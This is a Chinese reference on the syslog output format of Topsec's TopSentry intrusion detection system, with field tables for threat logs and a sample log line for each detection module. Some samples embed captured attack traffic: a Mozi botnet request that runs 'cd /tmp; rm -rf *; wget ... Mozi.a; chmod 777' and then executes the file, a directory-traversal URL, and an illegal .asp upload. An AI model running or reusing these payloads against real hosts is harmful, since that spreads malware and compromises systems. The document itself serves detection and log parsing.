# 天融信 TopSentry 原始日志说明

来源文件：`1-doc/天融信入侵检测系统天虎系列输出信息格式规范-发布版-V1.72-V3.2294.2198c.pdf`

> 本文整理 PDF 中 `3.4 安全威胁日志`（含 3.4.1～3.4.4）与 `附录 4.1 安全威胁日志` 示例。字段表按 pdfplumber 原生表格抽取，并对水印字符（`35:25:0170-20-520290111` 等）造成的换行/错列做了行内合并修正；完整定义以原 PDF 为准。

## 拟生成日志类型清单

> 按 broad 章节 `3.4 安全威胁日志` 归类；各 `recorder` 为功能子场景，不单独拆日志类型目录。原表名与现有 `安全威胁日志/rules.md` 一致。

| broad 章节 | 原表名 | 日志中文名 | 文档章节 | index | recorder 示例 | 日志类别（业务初判） |
| --- | --- | --- | --- | --- | --- | --- |
| 3.4 安全威胁日志 | `topas_topsentry_security_threat` | 安全威胁日志 | 3.4.3 攻击检测日志 等 | 301 / 302 | attack、tvdevent、ipsipbw、ipsintranetdefence、virus、urlfilter、ads_atk_log、ipssslbl、abnormal_flow、thrint | 告警日志 |

### recorder 子场景（附录 3.2 / 3.4 功能模块）

| 日志名称 | recorder | index | 说明 |
| --- | --- | --- | --- |
| 攻击检测日志 | `attack` | 301 | 攻击检测 |
| 僵尸主机日志 | `tvdevent` | 301 | 僵尸网络、木马控制 |
| 黑名单日志 | `ipsipbw` | 301 | IP/URL/会话黑名单 |
| Web 防护日志 | `ipsintranetdefence` | 301 | Web 防护攻击检测 |
| 异常流量日志 | `abnormal_flow` | 301 | 异常流量检测 |
| 加密流量检测日志 | `ipssslbl` | 301 | 加密流量检测 |
| URL 过滤日志 | `urlfilter` | 301 | URL 分类与访问过滤 |
| DDOS 日志 | `ads_atk_log` | 301 | DDOS 攻击 |
| 威胁情报日志 | `thrint` | 301 / 302 | 威胁情报匹配（非恶意文件 index=301；恶意文件 index=302） |
| 恶意软件日志 | `virus` | 302 | 恶意文件、病毒样本 |

## 公共格式说明

- 传输：Syslog（UDP/TCP）；格式：WELF（WebTrends Enhanced Log File Format），UTF-8 编码。
- 每条日志由多个 `key="value"` 结构组成，字段顺序须与文档一致，字段间以单个空格分隔。
- `value` 为空写 `key=""`；含 `"` 用 `\"` 转义，含 `\` 用 `\\` 转义；不可打印字符可输出为 `\xHH` 十六进制。
- UDP 单条最大 1400 字节（按字段截断）；TCP 最大 10000 字节，支持加密传输。
- 安全威胁日志结构：`公共部分（3.4.1）+ 安全威胁公共部分（3.4.2）+ 功能部分（3.4.3 或 3.4.4）`。
- 二进制字段（`fingerprint`、`req_header`、`req_body`、`resp_header`、`resp_body`）可选 Base64 或原始数据输出。
- 枚举参考：`dev_type` 见附录 3.1；`index` 见附录 3.2；`proto` 见附录 3.3；`op` 见附录 3.4；`app_pro` 见附录 3.5；`type`/`sub_type` 见附录 1、附录 2。

## 安全威胁日志

- 原表名 / log_type 标识：`topas_topsentry_security_threat`
- 日志中文名：安全威胁日志
- 文档章节：3.4 安全威胁日志
- index：`301`（多数 recorder）；`302`（`virus` 恶意软件日志、`thrint` 恶意文件类型）
- 日志类别（业务初判）：告警日志

### 3.4.1 公共部分

| 序号 | 关键字 | 字段名称 | 值类型 | 值域 | 示例 | 说明 | 必填 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 1 | vendor | 厂商 ID | 字符串 | 16 字节 | 天融信 topsec | 唯一标识厂商 | 是 |
| 2 | dev_type | 设备类型 | 数值 | 2 字节 | 见附录 3.1 设备类型编码表 |  | 是 |
| 3 | dev_name | 设备名称 | 字符串 | 32 字节 | TopsecOS | 默认值为 TopsecOS | 是 |
| 4 | dev_id | 设备 id | 字符串 | 64 字节 | 123456 | 取自设备 license 的 PSN | 否 |
| 5 | dev_ip | 管理地址 | 字符串 | 64 字节 | 192.168.23.1、1::2 | 管理 IP，支持 IPv6 | 是 |
| 6 | time | 时间 | 字符串 | 32 字节 | 2018-07-06 13:30:30 | 本地时间 | 是 |
| 7 | index | 日志类别 | 数值 | 2 字节 | 301 | 见附录 3.2 日志类别编码表 | 是 |
| 8 | recorder | 模块名 | 字符串 | 32 字节 | attack | 模块名 | 是 |

### 3.4.2 安全威胁公共部分

| 序号 | 关键字 | 字段名称 | 值类型 | 值域 | 示例 | 说明 | 必填 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 9 | type | 分类 | 数值 | 2 字节 | 1 | 见附录 1、附录 2 一级分类 | 是 |
| 10 | sub_type | 子分类 | 数值 | 2 字节 | 1115 | 见附录 1、附录 2 二级分类；没有子分类时为空 | 否 |
| 11 | level | 风险等级 | 数字 | 2 字节 | 2 | 1：高危；2：中危；3：低危；4：信息 | 是 |
| 12 | sid | 会话 ID | 数值 | 32 字节 | 6172202D78206C69 | 十六进制 | 是 |
| 13 | proto | 网络层协议 | 数值 | 2 字节 | 2 | 见附录 3.3 网络层协议编码表 | 是 |
| 14 | sip | 源地址 | 字符串 | 64 字节 | 192.168.23.1 |  | 是 |
| 15 | sport | 源端口 | 数值 | 2 字节，0~65535 | 6241 | ICMP 协议无端口时记为 0 | 是 |
| 16 | dip | 目的地址 | 字符串 | 64 字节 | 192.168.23.2 |  | 是 |
| 17 | dport | 目的端口 | 数值 | 2 字节，0~65535 | 8080 | ICMP 协议无端口时记为 0 | 是 |
| 18 | sipv6 | 源 IPv6 地址 | 字符串 | 64 字节 | 1::2 | 内部数值存储，隧道源 IP 地址 | 否 |
| 19 | dipv6 | 目的 IPv6 地址 | 字符串 | 64 字节 | 1::3 | 内部数值存储，隧道目的 IP 地址 | 否 |
| 20 | vid | VLAN id | 字符串 | 128 字节 | vlan | 设备可填入 vlan/vxlan | 否 |
| 21 | sdev | 入接口 | 字符串 | 32 字节 | feth20 |  | 否 |
| 22 | ddev | 出接口 | 字符串 | 32 字节 | feth21 |  | 否 |
| 23 | smac | 源物理地址 | 字符串 | 32 字节 | 00:0C:29:F6:5D:B8 | 内部数值存储 | 否 |
| 24 | dmac | 目的物理地址 | 字符串 | 32 字节 | 00:0C:29:F6:5D:B9 | 内部数值存储 | 否 |
| 25 | op | 动作 | 数值 | 2 字节 | 1 | 见附录 3.4 动作编码表 | 是 |

### 3.4.3 攻击检测日志功能字段

> 适用于 `recorder=attack` 及 URL 过滤、黑名单、DDOS、Web 防护、异常流量、加密流量、威胁情报等同类安全威胁日志功能字段。

| 序号 | 关键字 | 字段名称 | 值类型 | 值域 | 示例 | 说明 | 必填 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 26 | rule | 规则 id 或事件 ID | 数值 | 4 字节，1~10^9-1 | 155010 | URL 过滤、黑名单、DDOS 日志没有规则号 | 否 |
| 27 | msg | 规则名或事件描述 | 字符串 | 256 字节（威胁情报日志为 128 字节） | IIS 目录遍历攻击 | URL 过滤日志 msg 为"访问[分类]网站:URL"；威胁情报 msg 为规则库 name 字段 | 是 |
| 28 | repeat | 次数 | 数值 | 2 字节，1~65535 | 1 | 开启日志合并 | 是 |
| 29 | cve | CVE 编号 | 字符串 | 70 字节 | CVE-1999-1538,CVE-2009-2957 | 最多 5 个，逗号分隔 | 否 |
| 30 | app_pro | 应用层协议 | 数值 | 2 字节 | 1 | 见附录 3.5 应用层协议编码表 | 是 |
| 31 | app | 应用 | 字符串 | 32 字节 | HTTP 下载 |  | 是 |
| 32 | method | 协议命令 | 字符串 | 16 字节 | GET、PUT、POST | 仅 HTTP 和 FTP 协议 | 否 |
| 33 | appendix | 附加信息 | 字符串 | 512 字节 | http://example.com | 预定义及自定义规则记录应用协议相关信息；DNS 记录请求域名及响应 IP；HTTP 记录 url | 否 |
| 34 | response_code | 响应码 | 字符串 | 63 字节 | 200 OK |  | 否 |
| 35 | file | 取证报文文件名 | 字符串 | 256 字节 | 见 2.3 节 |  | 否 |
| 36 | client | 客户端信息 | 字符串 | 512 字节 | windows 7,firefox 60 | 操作系统,软件版本；未识别部分填充 --- | 否 |
| 37 | server | 服务器信息 | 字符串 | 512 字节 | Linux 2.6,apache 3.0 | 操作系统,软件版本；未识别部分填充 --- | 否 |
| 38 | sgeo | 源地理信息 | 字符串 | 128 字节 | 中国 山东省 济南市 | 国外地址仅显示国家 | 否 |
| 39 | dgeo | 目的地址信息 | 字符串 | 128 字节 | 中国 广东省 广州市 | 国外地址仅显示国家 | 否 |
| 40 | result | 判定结果 | 数值 | 2 字节 | 0：尝试；1：成功；2：失陷；3：失败 |  | 是 |
| 41 | x_forwarded_for | http 对应头域值 | 字符串 | 128 字节 | 10.10.10.2 | X-Forwarded-For | 否 |
| 42 | x_real_ip | http 对应头域值 | 字符串 | 64 字节 | 10.10.10.2 | X-Real-IP | 否 |
| 43 | direction | 攻击方向 | 字符串 | 28 字节 | c2s | c2s：攻击主机-受害主机；s2c：受害主机-攻击主机；v2r/a2r/r2v/n2n；文件 upload=c2s、download=s2c | 否 |
| 44 | fingerprint | 攻击指纹 | 字符串 | 2048 字节 | http_uri,63734E6577732E636769# | 格式："匹配类型,特征串(十六进制)#"，以 # 分割，支持多个 | 否 |
| 45 | req_header | 请求头 | 字符串 | 4560 字节（编码前长度） |  | Base64 编码 HTTP 请求头 | 否 |
| 46 | req_body | 请求体 | 字符串 | 4560 字节（编码前长度） |  | Base64 编码 HTTP GET/POST 完整内容；非 HTTP 时填充应用层载荷 | 否 |
| 47 | resp_header | 响应头 | 字符串 | 4560 字节（编码前长度） |  | Base64 编码 HTTP 响应头 | 否 |
| 48 | resp_body | 响应体 | 字符串 | 4560 字节（编码前长度） |  | Base64 编码 HTTP 响应体；非 HTTP 时填充应用层载荷 | 否 |
| 49 | policy | 策略 | 字符串 | 256 字节 |  | 黑白名单自定义规则名称 | 否 |
| 50 | confidence | 可信度 | 数值 | 2 字节 | 0：默认未知；1：低；2：中；3：高 |  | 是 |
| 51 | kill_chain | 攻击阶段 | 数值 | 2 字节 | 0：未知；1：侦察；2：武器化；3：载荷投递；4：漏洞利用；5：安装植入；6：命令和控制；7：目标达成 |  | 否 |
| 52 | malware_family | 恶意家族 | 字符串 | 32 字节 |  |  | 否 |
| 53 | att_group | 攻击组织 | 字符串 | 128 字节 |  | 攻击者组织名称 | 否 |
| 54 | ioc | ioc | 字符串 | 1024 字节 |  | 情报日志对应的 ip/url/domain/md5/sha1/sha256/email 信息 | 否 |
| 55 | ioc_type | 情报类型 | 数字 | 2 字节 | 1：域名；2：URL；3：文件；4：sock；5：邮箱；6：ip |  | 否 |
| 56 | domain | 域名 | 字符串 | 256 字节 | vulnerable.site.comtools | 应用协议为 DNS 或 HTTP 时记录域名 | 否 |
| 57 | extension1 | 扩展信息 | 字符串 | 1024 字节 |  | IP 头 Base64 编码 | 否 |
| 58 | extension2 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 59 | extension3 | 扩展信息 | 字符串 | 2048 字节 | http://www.xxxx.com | 黑名单及 URL 过滤日志填充重定向 url 信息 | 否 |
| 60 | extension4 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 61 | extension5 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 62 | extension6 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 63 | extension7 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 64 | extension8 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |

### 3.4.4 恶意软件日志功能字段

> 适用于 `recorder=virus`，index=302。

| 序号 | 关键字 | 字段名称 | 值类型 | 值域 | 示例 | 说明 | 必填 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 26 | rule | 规则 id | 数值 | 4 字节，1~10^9-1 | 155010 |  | 是 |
| 27 | msg | 规则名/事件描述 | 字符串 | 256 字节 | 安卓后门木马 |  | 是 |
| 28 | repeat | 次数 | 数值 | 2 字节，1~65535 | 1 | 开启日志合并 | 是 |
| 29 | file | 文件名 | 字符串 | 512 字节 | backdoor.apk |  | 是 |
| 30 | filetype | 文件类型 | 字符串 | 16 字节 | apk |  | 是 |
| 31 | filesize | 文件大小 | 数值 | 8 字节 | 121212121 |  | 是 |
| 32 | file_hash_alg | 哈希类型 | 数值 | 8 字节 | 1 | 0 非 hash 或未获取；1 md5；2 sha1；3 sha256 | 是 |
| 33 | md5 | 文件 MD5 | 字符串 | 32 字节 | 37424b8a5cde6ba1ae92920ed5442872 |  | 是 |
| 34 | sha1 | 文件 SHA1 | 字符串 | 128 字节 |  |  | 否 |
| 35 | sha256 | 文件 SHA256 | 字符串 | 128 字节 |  |  | 否 |
| 36 | file_name | 取证文件名 | 字符串 | 256 字节 | 20240912151238_80200002_xxx.pcap |  | 否 |
| 37 | app_pro | 应用层协议 | 数值 | 2 字节 | 1 | 见附录 3.5 应用层协议编码表 | 是 |
| 38 | app | 应用 | 字符串 | 32 字节 | HTTP 下载 |  | 是 |
| 39 | method | 协议命令 | 字符串 | 16 字节 | GET、PUT、POST | 仅 HTTP 和 FTP | 否 |
| 40 | appendix | 附加信息 | 字符串 | 512 字节 |  | 攻击关联信息，如 url、发件人信息等 | 否 |
| 41 | direction | 攻击方向 | 字符串 | 8 字节 | c2s | upload=c2s；download=s2c | 否 |
| 42 | policy | 策略 | 字符串 | 256 字节 |  | 黑白名单自定义规则名称 | 否 |
| 43 | sgeo | 源地理信息 | 字符串 | 128 字节 | 中国 山东省 济南市 | 国外地址仅显示国家 | 否 |
| 44 | dgeo | 目的地址信息 | 字符串 | 128 字节 | 中国 广东省 广州市 | 国外地址仅显示国家 | 否 |
| 45 | confidence | 可信度 | 数值 | 2 字节 | 0：未知；1：低；2：中；3：高 |  | 否 |
| 46 | kill_chain | 攻击阶段 | 数值 | 2 字节 | 0~7 |  | 否 |
| 47 | malware_family | 恶意家族 | 字符串 | 32 字节 |  |  | 否 |
| 48 | att_group | 攻击组织 | 字符串 | 128 字节 |  | 攻击者组织名称 | 否 |
| 49 | ioc | ioc | 字符串 | 1024 字节 |  | 情报信息，文件 sha256 | 否 |
| 50 | ioc_type | 情报类型 | 数字 | 2 字节 | 3：文件 | 1 域名；2 URL；3 文件；4 sock；5 邮箱；6 ip | 否 |
| 51 | domain | 域名 | 字符串 | 256 字节 |  | 应用协议为 DNS 或 HTTP 时记录域名 | 否 |
| 52 | extension1 | 扩展信息 | 字符串 | 1024 字节 |  | IP 头 Base64 编码 | 否 |
| 53 | extension2 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 54 | extension3 | 扩展信息 | 字符串 | 2048 字节 |  |  | 否 |
| 55 | extension4 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 56 | extension5 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 57 | extension6 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 58 | extension7 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |
| 59 | extension8 | 扩展信息 | 字符串 | 1024 字节 |  |  | 否 |

### 原始日志样例（附录 4.1）

#### 攻击检测日志

```text
vendor="topsec" dev_type="1" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-05-13 14:11:41" index="301" recorder="attack" type="1" sub_type="105" level="2" sid="6641af1c0000067" proto="2" sip="10.8.112.180" sport="5560" dip="202.106.199.37" dport="80" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="B8:AC:6F:3B:2B:FA" dmac="D8:24:BD:89:78:CB" op="1" rule="18820" msg="HTTP 服务目录遍历攻击" repeat="1" cve="CVE-2007-6317,CVE-2016-0490,CVE-2006-4354,CVE-2006-4490,CVE-2013-4823" app_pro="1" app="HTTP" method="GET" appendix="http://vulnerable.site.comtools/newdsn.exe?driver=Microsoft%2BAccess%2BDriver%2B%28*.mdb%29&dsn=Evil+samples+from+microsoft&dbq=..%2F..%2Fwwwroot%2Fevil.html&newdb=CREATE_DB" response_code="304 Not Modified" file="" client="---,Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 5.1; Trident/4.0; InfoPath.2; .NET CLR 2.0.50727; .NET CLR 3.0.4506.2152; .NET CLR 3.5.30729)" server="---,nginx/0.8.53" sgeo="Private IP" dgeo="中国 北京市" result="0" x_forwarded_for="" x_real_ip="" direction="c2s" fingerprint="http_uri,2E2E2F2E2E2F#" req_header="R0VUIC9uZXdkc24uZXhlP2RyaXZlcj1NaWNyb3NvZnQlMkJBY2Nlc3MlMkIlMjgqLm1kYiUyOSZkc249RXZpbCtzYW1wbGVzK2Zyb20rbWljcm9zb2Z0JmRicT0uLiUyRi4uJTJGd3d3cm9vdCUyRmV2aWwuaHRtbCZuZXdkYj1DUkVBVEVfREI=" req_body="" resp_header="SFRUUC8xLjEgMzA0IE5vdCBNb2RpZmllZA0KU2VydmVyOiBuZ2lueC8wLjguNTMNCkRhdGU6IFR1ZSwgMDQgRGVjIDIwMTIgMTA6NTQ6NTcgR01UDQpDb25uZWN0aW9uOiBjbG9zZQ==" resp_body="" policy="" confidence="1" kill_chain="4" malware_family="" att_group="" ioc="" ioc_type="" domain="vulnerable.site.comtools" extension1="" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### 僵尸主机日志

```text
vendor="topsec" dev_type="1" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-05-13 14:12:12" index="301" recorder="tvdevent" type="18" sub_type="1899" level="2" sid="6641af3c00000e4" proto="2" sip="123.118.15.16" sport="52103" dip="35.239.54.145" dport="80" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="E0:00:84:94:15:2A" dmac="48:2C:D0:49:8F:D9" op="1" rule="104173" msg="发现 Mozi 僵尸网络传播" repeat="1" cve="" app_pro="1" app="HTTP" method="GET" appendix="http://35.239.54.145:80/shell?cd+/tmp;rm+-rf+*;wget+http://192.168.1.1:8088/Mozi.a;chmod+777+Mozi.a;/tmp/Mozi.a+jaws" response_code="301 Moved Permanently" file="" client="---,Hello, world" server="---,Apache/2.4.29 (Ubuntu)" sgeo="中国 北京市 海淀区" dgeo="美国" result="2" x_forwarded_for="" x_real_ip="" direction="s2c" fingerprint="payload,474554#http_uri,77676574#http_uri,4D6F7A69#payload,557365722D4167656E743A2048656C6C6F2C20776F726C64#" req_header="R0VUIC9zaGVsbD9jZCsvdG1wO3JtKy01yZisqO3dnZXQraHR0cDovLzE5Mi4xNjguMS4xOjgwODgvTW96aS5hO2No bW9kKzc3NytNb3ppLmE7L3RtcC9Nb3ppLmEramF3cyBIVFRQLzEuMQ0KVXNlci1BZ2VudDogSGVsbG8sIHdvcmxkDQpIb3N0OiAzNS4yMzkuNTQuMTQ1OjgwDQpBY2NlcHQ6IHRleHQvaHRtbCxhcHBsaWNhdGlvbi94aHRtbCttbC9hcHBsaWNhdGlvbi94bWw7cT0wLjksaW1hZ2Uvd2VicCwqLyojO3E9MC44DQpDb25uZWN0aW9uOiBrZWVwLWFsaXZlDQo=" req_body="" resp_header="SFRUUC8xLjEgMzAxIE1vdmVkIFBlcm1hbmVudGx5DQpEYXRlOiBNb24sIDEwIE9jdCAyMDIyIDA0OjExOjE1IEdNVA0KU2VydmVyOiBBcGFjaGUvMi40LjI5IChVYnVudHUpDQpDb250ZW50LVR5cGU6IHRleHQvaHRtbDsgY2hhcnNldD1VVEYtOA0K" resp_body="" policy="" confidence="1" kill_chain="6" malware_family="" att_group="" ioc="" ioc_type="" domain="35.239.54.145:80" extension1="" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### 黑名单日志

```text
vendor="topsec" dev_type="1" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-05-23 10:46:46" index="301" recorder="ipsipbw" type="24" sub_type="2499" level="1" sid="664eae16000006a" proto="2" sip="172.16.67.100" sport="32858" dip="172.16.67.200" dport="80" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="00:0C:29:F1:4A:1D" dmac="00:0C:29:71:62:F3" op="2" rule="" msg="动态会话黑名单 [暴力破解, 目的IP:172.16.67.200]" repeat="1" cve="" app_pro="0" app="Others" method="" appendix="" response_code="" file="" client="" server="" sgeo="Private IP" dgeo="Private IP" result="1" x_forwarded_for="" x_real_ip="" direction="" fingerprint="" req_header="" req_body="" resp_header="" resp_body="" policy="" confidence="1" kill_chain="6" malware_family="" att_group="" ioc="" ioc_type="" domain="35.239.54.145:80" extension1="" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### Web 防护日志

```text
vendor="topsec" dev_type="1" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-05-13 15:46:44" index="301" recorder="ipsintranetdefence" type="13" sub_type="1303" level="2" sid="6641c564000209b" proto="2" sip="172.7.77.103" sport="39840" dip="172.7.77.106" dport="80" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="00:0C:29:04:2D:FC" dmac="00:0C:29:FD:AA:CB" op="1" rule="885298" msg="发现上传非法类型文件(文件扩展名:asp)" repeat="1" cve="" app_pro="1" app="HTTP 上传" method="POST" appendix="http://172.7.77.106/" response_code="200 OK" file="" client="---,curl/7.74.0" server="---,Apache/2.2.22 (Ubuntu)" sgeo="美国" dgeo="美国" result="1" x_forwarded_for="" x_real_ip="" direction="c2s" fingerprint="payload,617370#" req_header="UE9TVCAvIEhUVFAvMS4xDQpIb3N0OiAxNzIuNy43Ny4xMDYNClVzZXItQWdlbnQ6IGN1cmwvNy43NC4wDQpBY2NlcHQ6ICovKg0KQ29udGVudC1MZW5ndGg6IDIwODgNCkNvbnRlbnQtVHlwZTogbXVsdGlwYXJ0L2Zvcm0tZGF0YTsgYm91bmRhcnk9LS0tLS0tLS0tLS0tLS0tLS0tLS1lOTM5NjI2ZmU5N2YxMDkwDQo=" req_body="LS0tLS0tLS0tLS0tLS0tLS0tLS1lOTM5NjI2ZmU5N2YxMDkwDQpDb250ZW50LURpc3Bvc2l0aW9uOiBmb3JtLWRhdGE7IG5hbWU9ImZpbGVuYW1lIjsgZmlsZW5hbWU9IjA0bCP57uE5YaF6YOo5Lqk5rWB5LiT55SoLmFzcCINCkNvbnRlbnQtVHlwZTogYXBwbGljYXRpb24vb2N0ZXQtc3RyZWFtDQo=" resp_header="SFRUUC8xLjEgMjAwIE9LDQpEYXRlOiBGcmksIDE5IE1heSAyMDIzIDE5OjA2OjU2IEdNVA0KU2VydmVyOiBBcGFjaGUvMi4yLjIyIChVYnVudHUpDQpDb250ZW50LUxlbmd0aDogMTcNCg==" resp_body="aGksIGl0IGlzIGFwYWNoZQo=" policy="" confidence="0" kill_chain="3" malware_family="" att_group="" ioc="" ioc_type="" domain="172.7.77.106" extension1="" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### 异常流量日志

```text
vendor="topsec" dev_type="1" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-05-23 15:41:45" index="301" recorder="abnormal_flow" type="19" sub_type="1907" level="3" sid="664ef338000e6c6" proto="3" sip="10.12.4.101" sport="65096" dip="51.255.48.78" dport="53" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="00:08:02:1C:47:AE" dmac="20:E5:2A:B6:93:F1" op="1" rule="785225" msg="检测到DNS隧道通信：域名次数" repeat="1" cve="" app_pro="4" app="DNS" method="" appendix="beetfeetlife.bit:47.52.45.178" response_code="Noerror(0)" file="" client="" server="" sgeo="Private IP" dgeo="法国" result="0" x_forwarded_for="" x_real_ip="" direction="s2c" fingerprint="" req_header="" req_body="QPMBAAABAAAAAAAADGJlZXRmZWV0bGlmZQNiaXQAAAEAAQ==" resp_header="" resp_body="QPOBgAABAAEAAQACDGJlZXRmZWV0bGlmZQNiaXQAAAEAAcAMAAEAAQAAAgcABC80LbLAGQACAAEAAABzFABIDbnM5B29wZW5uaWMEZ2x1ZQDAPgABAAEAAAeIAASuijAdwD4AHAABAAAHiAAQJgSogAgAAKEAAAAAA5CogAQ==" policy="" confidence="3" kill_chain="6" malware_family="" att_group="" ioc="" ioc_type="" domain="beetfeetlife.bit" extension1="" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### 加密流量检测日志

```text
vendor="topsec" dev_type="1" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-05-13 15:58:53" index="301" recorder="ipssslbl" type="19" sub_type="1999" level="1" sid="6641c83d00328b8" proto="2" sip="10.8.12.101" sport="50166" dip="179.60.144.143" dport="443" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="00:08:02:1C:47:AE" dmac="20:E5:2A:B6:93:F1" op="1" rule="909941" msg="恶意的SSL 证书 IcedID CnC" repeat="1" cve="" app_pro="2" app="HTTPS" method="" appendix="" response_code="" file="" client="" server="" sgeo="Private IP" dgeo="巴拿马" result="0" x_forwarded_for="" x_real_ip="" direction="c2s" fingerprint="" req_header="" req_body="" resp_header="" resp_body="" policy="" confidence="0" kill_chain="6" malware_family="" att_group="" ioc="" ioc_type="" domain="" extension1="" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### URL 过滤日志

```text
vendor="topsec" dev_type="1" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-05-13 15:52:01" index="301" recorder="urlfilter" type="26" sub_type="2699" level="3" sid="6641c6a10028a94" proto="2" sip="1.2.1.2" sport="54842" dip="1.2.1.9" dport="80" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="00:50:56:BF:31:C0" dmac="00:0C:29:2C:E0:15" op="1" rule="" msg="访问网上购物网站:http://www.taobao.com/" repeat="1" cve="" app_pro="1" app="HTTP" method="GET" appendix="http://www.taobao.com/" response_code="200 OK" file="" client="---,Mozilla/5.0 (Windows NT 6.1; WOW64; rv:52.0) Gecko/20100101 Firefox/52.0" server="---,Apache/2.4.39 (Win64) OpenSSL/1.1.1b mod_fcgid/2.3.9a mod_log_rotate/1.02" sgeo="中国 福建省" dgeo="中国 福建省" result="0" x_forwarded_for="" x_real_ip="" direction="c2s" fingerprint="" req_header="" req_body="" resp_header="" resp_body="" policy="" confidence="0" kill_chain="0" malware_family="" att_group="" ioc="" ioc_type="" domain="www.taobao.com" extension1="" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### DDOS 日志

```text
vendor="topsec" dev_type="0" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-07-24 14:49:20" index="301" recorder="ads_atk_log" type="3" sub_type="399" level="2" sid="2028" proto="2" sip="10.33.70.69" sport="30028" dip="10.33.70.187" dport="56418" sipv6="" dipv6="" vid="" sdev="" ddev="" smac="" dmac="" op="2" rule="0" msg="zone:test attack_type:synackflood status:active occur_time:2024-07-24 14:49:18" repeat="1" cve="" app_pro="0" app="" method="" appendix="" response_code="" file="" client="" server="" sgeo="" dgeo="" result="0" x_forwarded_for="" x_real_ip="" direction="" fingerprint="" req_header="" req_body="" resp_header="" resp_body="" policy="" confidence="0" kill_chain="3" malware_family="" att_group="" ioc="" ioc_type="" domain="" extension1="" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### 威胁情报日志（非恶意文件类型）

```text
vendor="topsec" dev_type="1" dev_name="TopsecOS" dev_id="123456" dev_ip="192.168.223.188" time="2024-05-23 13:38:14" index="301" recorder="thrint" type="24" sub_type="2499" level="1" sid="664ed64600000b6" proto="2" sip="fde0:6477:1e3f::1:39" sport="30285" dip="fde0:6477:1e3f::2:69" dport="80" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="02:1A:C5:01:00:00" dmac="02:1A:C5:02:00:00" op="1" rule="1000001" msg="iphv6" repeat="1" cve="" app_pro="0" app="Others" method="" appendix="" response_code="" file="" client="" server="" sgeo="Unknown" dgeo="Unknown" result="0" x_forwarded_for="" x_real_ip="" direction="c2s" fingerprint="iph,d800ee080000000000000000000000020603b0403000000000a00000000000000000000000000#" req_header="" req_body="" resp_header="" resp_body="" policy="" confidence="0" kill_chain="0" malware_family="" att_group="" ioc="fde0:6477:1e3f::1:39" ioc_type="6" domain="" extension1="YAAAAAAkBkBwAO4IAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

#### 恶意软件日志

```text
vendor="topsec" dev_type="0" dev_name="TopsecOS" dev_id="12456" dev_ip="192.168.223.188" time="2024-09-12 17:35:48" index="302" recorder="virus" type="0302" sub_type="0302209" level="2" sid="66e2b5f1000000d" proto="2" sip="66.1.1.3" sport="200" dip="66.1.1.1" dport="52853" sipv6="" dipv6="" vid="" sdev="feth0" ddev="" smac="00:0C:29:22:9D:C6" dmac="00:1E:4F:36:AD:64" op="1" rule="80200002" msg="Trojan/Generic.ec3e" repeat="1" file="!!AABBCC_0000028d" filetype="DLL" filesize="174592" file_hash_alg="0" md5="ec3e8e7f7dae1d78940bde1c22074b5f" sha1="" sha256="" file_name="20240912173545_80200002_ec3e8e7f7dae1d78940bde1c22074b5f_66.1.1.3_66.1.1.1_FTP_66e2b5f1000000d.pcap" app_pro="80" app="FTP" method="RETR" appendix="" direction="s2c" sgeo="美国" dgeo="美国" policy="" confidence="3" kill_chain="3" malware_family="" att_group="" ioc="" ioc_type="" domain="" extension1="E\\x00\\x05\\xdc\\x10\\x94@\\x00\\x80\\x06\\x82B\\x01\\x01\\x03\\x42\\x01\\x01\\x01" extension2="" extension3="" extension4="" extension5="" extension6="" extension7="" extension8=""
```

## 编码表摘录

### 网络层协议编码（附录 3.3）

| 编码 | 网络层协议 | 说明 |
| --- | --- | --- |
| 1 | ip |  |
| 2 | tcp |  |
| 3 | udp |  |
| 4 | icmp |  |
| 5 | arp |  |

### 动作编码（附录 3.4）

| 编码 | 动作 | 说明 |
| --- | --- | --- |
| 1 | alert：告警 |  |
| 2 | deny：阻断 |  |
| 3 | tcp_reset：发送 reset |  |
